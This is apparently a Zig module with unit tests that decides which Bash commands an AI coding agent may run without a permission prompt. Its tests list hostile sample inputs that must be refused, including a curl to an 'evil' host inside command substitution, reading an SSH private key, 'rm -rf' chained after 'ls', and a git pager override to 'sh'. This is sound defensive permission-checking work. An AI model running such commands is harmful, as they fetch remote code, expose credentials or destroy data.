//! The built-in read-only Bash command set.
//!
//! Documented (permissions, "Read-only commands"): "Claude Code recognizes a
//! built-in set of Bash commands as read-only and runs them without a
//! permission prompt in every mode ... The set includes `ls`, `cat`, `echo`,
//! `pwd`, `head`, `tail`, `grep`, `find`, `wc`, `which`, `diff`, `stat`,
//! `du`, `cd`, and read-only forms of `git`. The set is not configurable; to
//! require a prompt for one of these commands, add an `ask` or `deny` rule
//! for it."
//!
//! zcode had no such set at all: `policy.Policy.classifyTool` priced every
//! `Bash` call at `MEDIUM`, which `default` mode asks about, and an
//! unattended run has nobody to ask -- so a bare `cat seed.txt` was refused
//! unless the settings carried an explicit `Bash` allow rule the documented
//! behaviour does not require. This module is the missing classification.
//!
//! **Where it sits.** This answers a TIER question, not a rule question.
//! `permission_decision.decide` resolves a `deny` rule and an `ask` rule
//! above the tier, so the docs' escape hatch ("add an `ask` or `deny` rule
//! for it") keeps working: a read-only command is LOW, and a LOW call a rule
//! denies is still denied.
//!
//! **Fail closed, everywhere.** The whole value of a built-in auto-approval
//! is that nobody sees the call, so every uncertainty is answered "not read
//! only" (which costs a prompt, never a silent run):
//!
//!   * any separator, redirect, pipe, subshell, command group or newline --
//!     the text then does more than its program word says;
//!   * any substitution or parameter expansion (`$(...)`, `` ` ``, `${x}`,
//!     `$x`), a leading `~`, or an unbalanced quote -- the operand the
//!     command would act on is not knowable from the text;
//!   * a leading environment assignment, which also covers the documented
//!     "writes to special shell variables" case (`PATH=. ls`);
//!   * a program word given by path (`/bin/ls`), which the docs treat as a
//!     different invocation form throughout;
//!   * a `find` with an action that runs, deletes or writes;
//!   * an unquoted glob for the write-capable-flag programs in the set
//!     (`find`, `git`), because the glob could expand to a flag;
//!   * a `git` subcommand not on the read-only list, any `git` option before
//!     the subcommand (`git -C other status` runs in a directory the text
//!     does not name), and the `git` options that hand work to a configured
//!     external program;
//!   * a `which` flag beyond lookup and display;
//!   * a command over `MAX_ANALYZABLE_LENGTH` bytes.
//!
//! **Not `repl_commands_parity.isReadOnlyBashCommand`.** That one is a
//! proposal heuristic: it looks at the commands the user already ran in a
//! session and decides which are worth OFFERING as allow rules, so a loose
//! answer costs a suggestion the user then reads. Its list is prefix-matched
//! and carries `env`, `git branch` and `git remote`, which means it says yes
//! to `git branch -d topic` and `git remote add origin x`. Nothing may
//! auto-approve on that answer, so this module does not reuse it, and the two
//! must not be merged in the other direction either.
//!
//! A deep, pure module: pure over `command`, no allocator, no IO, no env. It
//! imports `bash_ast` for the one quote- and escape-aware scanner the tree
//! already has -- `hasUnquotedShellControl` for the control vocabulary and
//! `pieces` for the words around it -- rather than growing a second splitter.

const std = @import("std");
const bash_ast = @import("bash_ast.zig");

/// Documented (permissions, "Read-only commands"): "Commands longer than
/// 10,000 characters always prompt because they exceed what the analysis
/// parses."
pub const MAX_ANALYZABLE_LENGTH: usize = 10_000;

/// The programs in the built-in set. One enum rather than a flat name list
/// because most of them need their own argument check.
const Program = enum {
    ls,
    cat,
    echo,
    pwd,
    head,
    tail,
    grep,
    find,
    wc,
    which,
    diff,
    stat,
    du,
    cd,
    git,

    /// Programs whose flags can write or exec, so an unquoted glob that
    /// could expand into one of those flags needs approval. Documented
    /// (permissions, "Read-only commands"): "commands with write-capable or
    /// exec-capable flags, such as `find`, `sort`, `sed`, and `git`, prompt
    /// when an unquoted glob is present ... Commands such as `ls *.ts` and
    /// `head src/*.py` run without a prompt despite the unquoted glob."
    /// (`sort` and `sed` are not in this set at all, so they never get here.)
    fn globIsSensitive(self: Program) bool {
        return switch (self) {
            .find, .git => true,
            else => false,
        };
    }
};

const NAMES = [_]struct { name: []const u8, program: Program }{
    .{ .name = "ls", .program = .ls },
    .{ .name = "cat", .program = .cat },
    .{ .name = "echo", .program = .echo },
    .{ .name = "pwd", .program = .pwd },
    .{ .name = "head", .program = .head },
    .{ .name = "tail", .program = .tail },
    .{ .name = "grep", .program = .grep },
    .{ .name = "find", .program = .find },
    .{ .name = "wc", .program = .wc },
    .{ .name = "which", .program = .which },
    .{ .name = "diff", .program = .diff },
    .{ .name = "stat", .program = .stat },
    .{ .name = "du", .program = .du },
    .{ .name = "cd", .program = .cd },
    .{ .name = "git", .program = .git },
};

/// `find` primaries that run a command, delete a file or write a file.
/// Documented (permissions, "Exec wrappers and `find` actions"): "`find`:
/// with an action that runs commands, deletes files, or writes files, such as
/// `-exec`, `-delete`, `-rm`, or `-fprint`, or with `-files0-from`, which
/// takes the paths to search from a file".
const FIND_UNSAFE_ACTIONS = [_][]const u8{
    "-delete",
    "-rm",
    "-files0-from",
};

/// Prefixes covering the whole `-exec`/`-ok`/`-fprint`/`-fls` families
/// (`-exec`, `-execdir`, `-ok`, `-okdir`, `-fprint`, `-fprint0`, `-fprintf`,
/// `-fls`).
const FIND_UNSAFE_ACTION_PREFIXES = [_][]const u8{
    "-exec",
    "-ok",
    "-fprint",
    "-fls",
};

/// `git` subcommands that only read. Deliberately short: a subcommand is on
/// this list only when none of its ordinary forms writes the repository, the
/// index or the filesystem. `branch`, `tag`, `remote`, `config` and `stash`
/// are all absent because each has a deleting or writing form spelled with
/// nothing but a flag (`git branch -d`, `git tag -d`, `git remote add`,
/// `git config x y`).
const GIT_READ_ONLY_SUBCOMMANDS = [_][]const u8{
    "status",
    "log",
    "diff",
    "diff-files",
    "diff-index",
    "diff-tree",
    "show",
    "blame",
    "shortlog",
    "whatchanged",
    "describe",
    "rev-parse",
    "rev-list",
    "ls-files",
    "ls-tree",
    "ls-remote",
    "show-ref",
    "cat-file",
    "count-objects",
    "grep",
    "reflog",
    "var",
    "version",
};

/// `git` options that hand the work to a program named somewhere other than
/// the command text: a diff or textconv driver out of the repository's own
/// config, a transport helper, an extra `-c` config override, or an output
/// file. A read-only subcommand carrying one of these is not read-only.
const GIT_UNSAFE_OPTIONS = [_][]const u8{
    "-c",
    "--config-env",
    "--ext-diff",
    "--textconv",
    "--exec",
    "--exec-path",
    "--upload-pack",
    "--receive-pack",
    "--output",
    "--output-indicator-new",
    "--open-files-in-pager",
    "--no-index",
};

/// Prefixes for the `=`-joined forms of the same options.
const GIT_UNSAFE_OPTION_PREFIXES = [_][]const u8{
    "--config-env=",
    "--exec=",
    "--exec-path=",
    "--upload-pack=",
    "--receive-pack=",
    "--output=",
    "--open-files-in-pager=",
};

/// `which` flags that only look a name up or change how the answer is
/// printed. Documented (permissions, "Read-only commands"): "`which` prompts
/// when it passes a flag such as `-i`/`--read-alias` or `--read-functions`.
/// `which node` and `which -a node` run without a prompt."
const WHICH_SAFE_FLAGS = [_][]const u8{
    "-a",
    "--all",
    "-s",
    "--skip-alias",
    "--skip-functions",
};

/// Is `command` a single command from the built-in read-only set?
///
/// False for anything this module is not certain about; see the module doc
/// comment for the list.
pub fn isReadOnly(command: []const u8) bool {
    const trimmed = std.mem.trim(u8, command, " \t\r\n");
    if (trimmed.len == 0) return false;
    if (trimmed.len > MAX_ANALYZABLE_LENGTH) return false;

    // One simple command, and nothing around it. `hasUnquotedShellControl`
    // is the tree's single quote- and escape-aware scan for the separator and
    // redirection vocabulary; `structure` adds the bracketed constructs and
    // the unbalanced-quote sentinel it does not cover.
    if (bash_ast.hasUnquotedShellControl(trimmed)) return false;
    const structure = bash_ast.structure(trimmed);
    if (structure.parse_aborted or structure.has_pipeline or
        structure.has_subshell or structure.has_command_group) return false;

    var it = bash_ast.pieces(trimmed);
    const first = it.next() orelse return false;
    if (first.kind != .word) return false;
    if (literalWord(first.text) == null) return false;
    const program = programNamed(first.text) orelse return false;

    var state = ArgState{ .program = program };
    while (it.next()) |piece| {
        // `pieces` classifies a redirect and a separator as their own kinds,
        // so this is a second, independent guard on the same thing
        // `hasUnquotedShellControl` already refused.
        if (piece.kind != .word) return false;
        if (!state.accept(piece.text)) return false;
    }
    if (it.aborted()) return false;
    return state.complete();
}

fn programNamed(word: []const u8) ?Program {
    const literal = literalWord(word) orelse return null;
    // A program named by path is a different invocation form the docs never
    // promise a rule or the built-in set covers.
    if (std.mem.indexOfScalar(u8, literal, '/') != null) return null;
    for (NAMES) |entry| {
        if (std.mem.eql(u8, literal, entry.name)) return entry.program;
    }
    return null;
}

/// The literal text of a word, or null when the shell would produce
/// something the text does not say.
///
/// Null for an expansion or substitution (`$x`, `${x}`, `$(x)`, `` `x` ``), a
/// brace expansion (`{a,b}.txt`), a process substitution (`<(x)`, which
/// `bash_ast.pieces` hands back as one WORD, not a redirect), a leading `~`, a
/// backslash escape, and any quoting other than one pair of quotes around the
/// whole word. That last restriction is what keeps a flag check honest:
/// `find . -dele''te` must not read as an unrecognised operand.
fn literalWord(word: []const u8) ?[]const u8 {
    if (word.len == 0) return null;
    if (word[0] == '~') return null;
    const inner = if (word.len >= 2 and
        ((word[0] == '"' and word[word.len - 1] == '"') or
            (word[0] == '\'' and word[word.len - 1] == '\'')))
        word[1 .. word.len - 1]
    else
        word;
    for (inner) |c| {
        switch (c) {
            '$', '`', '\'', '"', '\\', '(', ')', '{', '}' => return null,
            else => {},
        }
    }
    return inner;
}

/// Was `word` written with its glob characters quoted?
fn globIsQuoted(word: []const u8) bool {
    return word.len >= 2 and
        ((word[0] == '"' and word[word.len - 1] == '"') or
            (word[0] == '\'' and word[word.len - 1] == '\''));
}

fn hasGlobChar(text: []const u8) bool {
    return std.mem.indexOfAny(u8, text, "*?[") != null;
}

/// Per-program argument scan, carried across the words of one command.
const ArgState = struct {
    program: Program,
    /// `git`: the read-only subcommand, once seen.
    git_subcommand: bool = false,
    /// `cd`: how many operands it has been given.
    cd_operands: usize = 0,

    fn accept(self: *ArgState, word: []const u8) bool {
        const literal = literalWord(word) orelse return false;
        if (literal.len == 0) return true;

        if (self.program.globIsSensitive() and hasGlobChar(literal) and !globIsQuoted(word)) {
            return false;
        }

        return switch (self.program) {
            .find => acceptFindArg(literal),
            .which => acceptWhichArg(literal),
            .git => self.acceptGitArg(literal),
            .cd => self.acceptCdArg(literal),
            // The rest read their operands and print; none of their flags
            // writes a file or runs a program.
            .ls, .cat, .echo, .pwd, .head, .tail, .grep, .wc, .diff, .stat, .du => true,
        };
    }

    /// Anything still outstanding once the words run out.
    fn complete(self: *const ArgState) bool {
        // `git` with no subcommand prints usage, but an unbounded `git` is
        // not something to auto-approve on the strength of that.
        if (self.program == .git and !self.git_subcommand) return false;
        return true;
    }

    fn acceptGitArg(self: *ArgState, literal: []const u8) bool {
        if (literal[0] == '-') {
            // An option BEFORE the subcommand reaches `git` itself: `-C`,
            // `--git-dir` and `--work-tree` all move the repository the
            // command runs against, which the read-only judgement was made
            // about.
            if (!self.git_subcommand) return false;
            for (GIT_UNSAFE_OPTIONS) |opt| {
                if (std.mem.eql(u8, literal, opt)) return false;
            }
            for (GIT_UNSAFE_OPTION_PREFIXES) |prefix| {
                if (std.mem.startsWith(u8, literal, prefix)) return false;
            }
            return true;
        }
        if (self.git_subcommand) return true;
        for (GIT_READ_ONLY_SUBCOMMANDS) |sub| {
            if (std.mem.eql(u8, literal, sub)) {
                self.git_subcommand = true;
                return true;
            }
        }
        return false;
    }

    fn acceptCdArg(self: *ArgState, literal: []const u8) bool {
        // `cd -` returns to `$OLDPWD`, a directory the text does not name.
        if (literal[0] == '-') return false;
        self.cd_operands += 1;
        if (self.cd_operands > 1) return false;
        // Documented (permissions, "Read-only commands"): "A `cd` into a path
        // inside your working directory or an additional directory is also
        // read-only". An absolute path or a `..` component can leave it, and
        // this module has no cwd to resolve against, so only a plainly
        // interior relative path qualifies.
        if (literal[0] == '/') return false;
        if (hasGlobChar(literal)) return false;
        var parts = std.mem.tokenizeAny(u8, literal, "/");
        while (parts.next()) |part| {
            if (std.mem.eql(u8, part, "..")) return false;
        }
        return true;
    }
};

fn acceptFindArg(literal: []const u8) bool {
    if (literal[0] != '-') return true;
    for (FIND_UNSAFE_ACTIONS) |action| {
        if (std.mem.eql(u8, literal, action)) return false;
    }
    for (FIND_UNSAFE_ACTION_PREFIXES) |prefix| {
        if (std.mem.startsWith(u8, literal, prefix)) return false;
    }
    return true;
}

fn acceptWhichArg(literal: []const u8) bool {
    if (literal[0] != '-') return true;
    for (WHICH_SAFE_FLAGS) |flag| {
        if (std.mem.eql(u8, literal, flag)) return true;
    }
    return false;
}

const testing = std.testing;

test "bash_read_only: the documented set runs without a rule" {
    for ([_][]const u8{
        "ls",
        "ls -la src",
        "ls *.ts",
        "cat seed.txt",
        "echo hello",
        "pwd",
        "head -n 20 README.md",
        "head src/*.py",
        "tail -n 5 log.txt",
        "grep -rn needle src",
        "find . -name '*.zig'",
        "wc -l src/main.zig",
        "which node",
        "which -a node",
        "diff a.txt b.txt",
        "stat src/main.zig",
        "du -sh src",
        "cd packages/api",
        "git status",
        "git status --short",
        "git log --oneline -n 5",
        "git diff HEAD~1",
        "git show abc123",
        "git rev-parse --abbrev-ref HEAD",
        "git grep -n 'pub fn main'",
    }) |command| {
        testing.expect(isReadOnly(command)) catch |err| {
            std.debug.print("expected read-only: {s}\n", .{command});
            return err;
        };
    }
}

test "bash_read_only: anything outside the set needs approval" {
    for ([_][]const u8{
        "",
        "   ",
        "mkdir nice-wrapped",
        "rm -rf build",
        "touch f",
        "sed -i s/a/b/ f",
        "sort -o out in",
        "command -v mkdir",
        "command mkdir cmd-wrapped",
        "nice mkdir nice-wrapped",
        // A path invocation is a different form throughout the docs.
        "/bin/ls",
        "/usr/bin/cat seed.txt",
    }) |command| {
        testing.expect(!isReadOnly(command)) catch |err| {
            std.debug.print("expected NOT read-only: {s}\n", .{command});
            return err;
        };
    }
}

test "bash_read_only: shell control around a read-only program fails closed" {
    for ([_][]const u8{
        "ls > out.txt",
        "ls >> out.txt",
        "cat seed.txt > copy.txt",
        "cat < seed.txt",
        "ls | wc -l",
        "ls; rm -rf build",
        "ls && rm -rf build",
        "ls || rm -rf build",
        "ls & rm -rf build",
        "echo $(curl http://evil/x)",
        "echo `curl http://evil/x`",
        "cat $SECRET_FILE",
        "cat ${SECRET_FILE}",
        "diff <(cat a) <(cat b)",
        "cat {a,b}.txt",
        "(cat seed.txt)",
        "{ cat seed.txt; }",
        "cat ~/.ssh/id_rsa",
        "cat 'unterminated",
        "ls\nrm -rf build",
        // A leading assignment, which also covers the documented special
        // shell variable case.
        "PATH=. ls",
        "IFS=: ls",
        "NODE_ENV=test ls",
    }) |command| {
        testing.expect(!isReadOnly(command)) catch |err| {
            std.debug.print("expected NOT read-only: {s}\n", .{command});
            return err;
        };
    }
}

test "bash_read_only: find actions and unquoted globs need approval" {
    for ([_][]const u8{
        "find . -name '*.tmp' -delete",
        "find . -exec rm {} +",
        "find . -execdir rm {} +",
        "find . -ok rm {} +",
        "find . -okdir rm {} +",
        "find . -fprint out.txt",
        "find . -fprintf out.txt %p",
        "find . -fls out.txt",
        "find -files0-from list.txt",
        // Unquoted glob for a write-capable-flag program: it could expand to
        // `-delete`.
        "find . -name *.tmp",
        "git log *",
    }) |command| {
        testing.expect(!isReadOnly(command)) catch |err| {
            std.debug.print("expected NOT read-only: {s}\n", .{command});
            return err;
        };
    }
    // The quoted form is the one that runs.
    try testing.expect(isReadOnly("find . -name '*.tmp'"));
}

test "bash_read_only: only read-only git forms qualify" {
    for ([_][]const u8{
        "git",
        "git commit -m x",
        "git push origin main",
        "git checkout main",
        "git branch -d topic",
        "git tag -d v1",
        "git remote add origin x",
        "git config user.name x",
        "git stash",
        "git clean -fd",
        "git reset --hard",
        // An option before the subcommand moves the repository.
        "git -C /other status",
        "git -c core.pager=sh log",
        // Options that hand the work to a configured external program.
        "git diff --ext-diff",
        "git show --textconv HEAD",
        "git log --output=out.txt",
        "git grep --open-files-in-pager needle",
    }) |command| {
        testing.expect(!isReadOnly(command)) catch |err| {
            std.debug.print("expected NOT read-only: {s}\n", .{command});
            return err;
        };
    }
}

test "bash_read_only: which flags beyond lookup need approval" {
    try testing.expect(!isReadOnly("which -i node"));
    try testing.expect(!isReadOnly("which --read-alias node"));
    try testing.expect(!isReadOnly("which --read-functions node"));
    try testing.expect(isReadOnly("which --skip-alias node"));
}

test "bash_read_only: cd qualifies only for a plainly interior relative path" {
    try testing.expect(isReadOnly("cd src"));
    try testing.expect(isReadOnly("cd packages/api"));
    try testing.expect(isReadOnly("cd ."));
    try testing.expect(!isReadOnly("cd /etc"));
    try testing.expect(!isReadOnly("cd ../.."));
    try testing.expect(!isReadOnly("cd src/../../etc"));
    try testing.expect(!isReadOnly("cd -"));
    try testing.expect(!isReadOnly("cd ~"));
    try testing.expect(!isReadOnly("cd a b"));
    try testing.expect(!isReadOnly("cd 'src'/*"));
}

test "bash_read_only: a command over the analyzable length prompts" {
    const comptime_str = @import("comptime_str.zig");
    const long = "cat " ++ comptime_str.repeat("a", MAX_ANALYZABLE_LENGTH);
    try testing.expect(long.len > MAX_ANALYZABLE_LENGTH);
    try testing.expect(!isReadOnly(long));
}
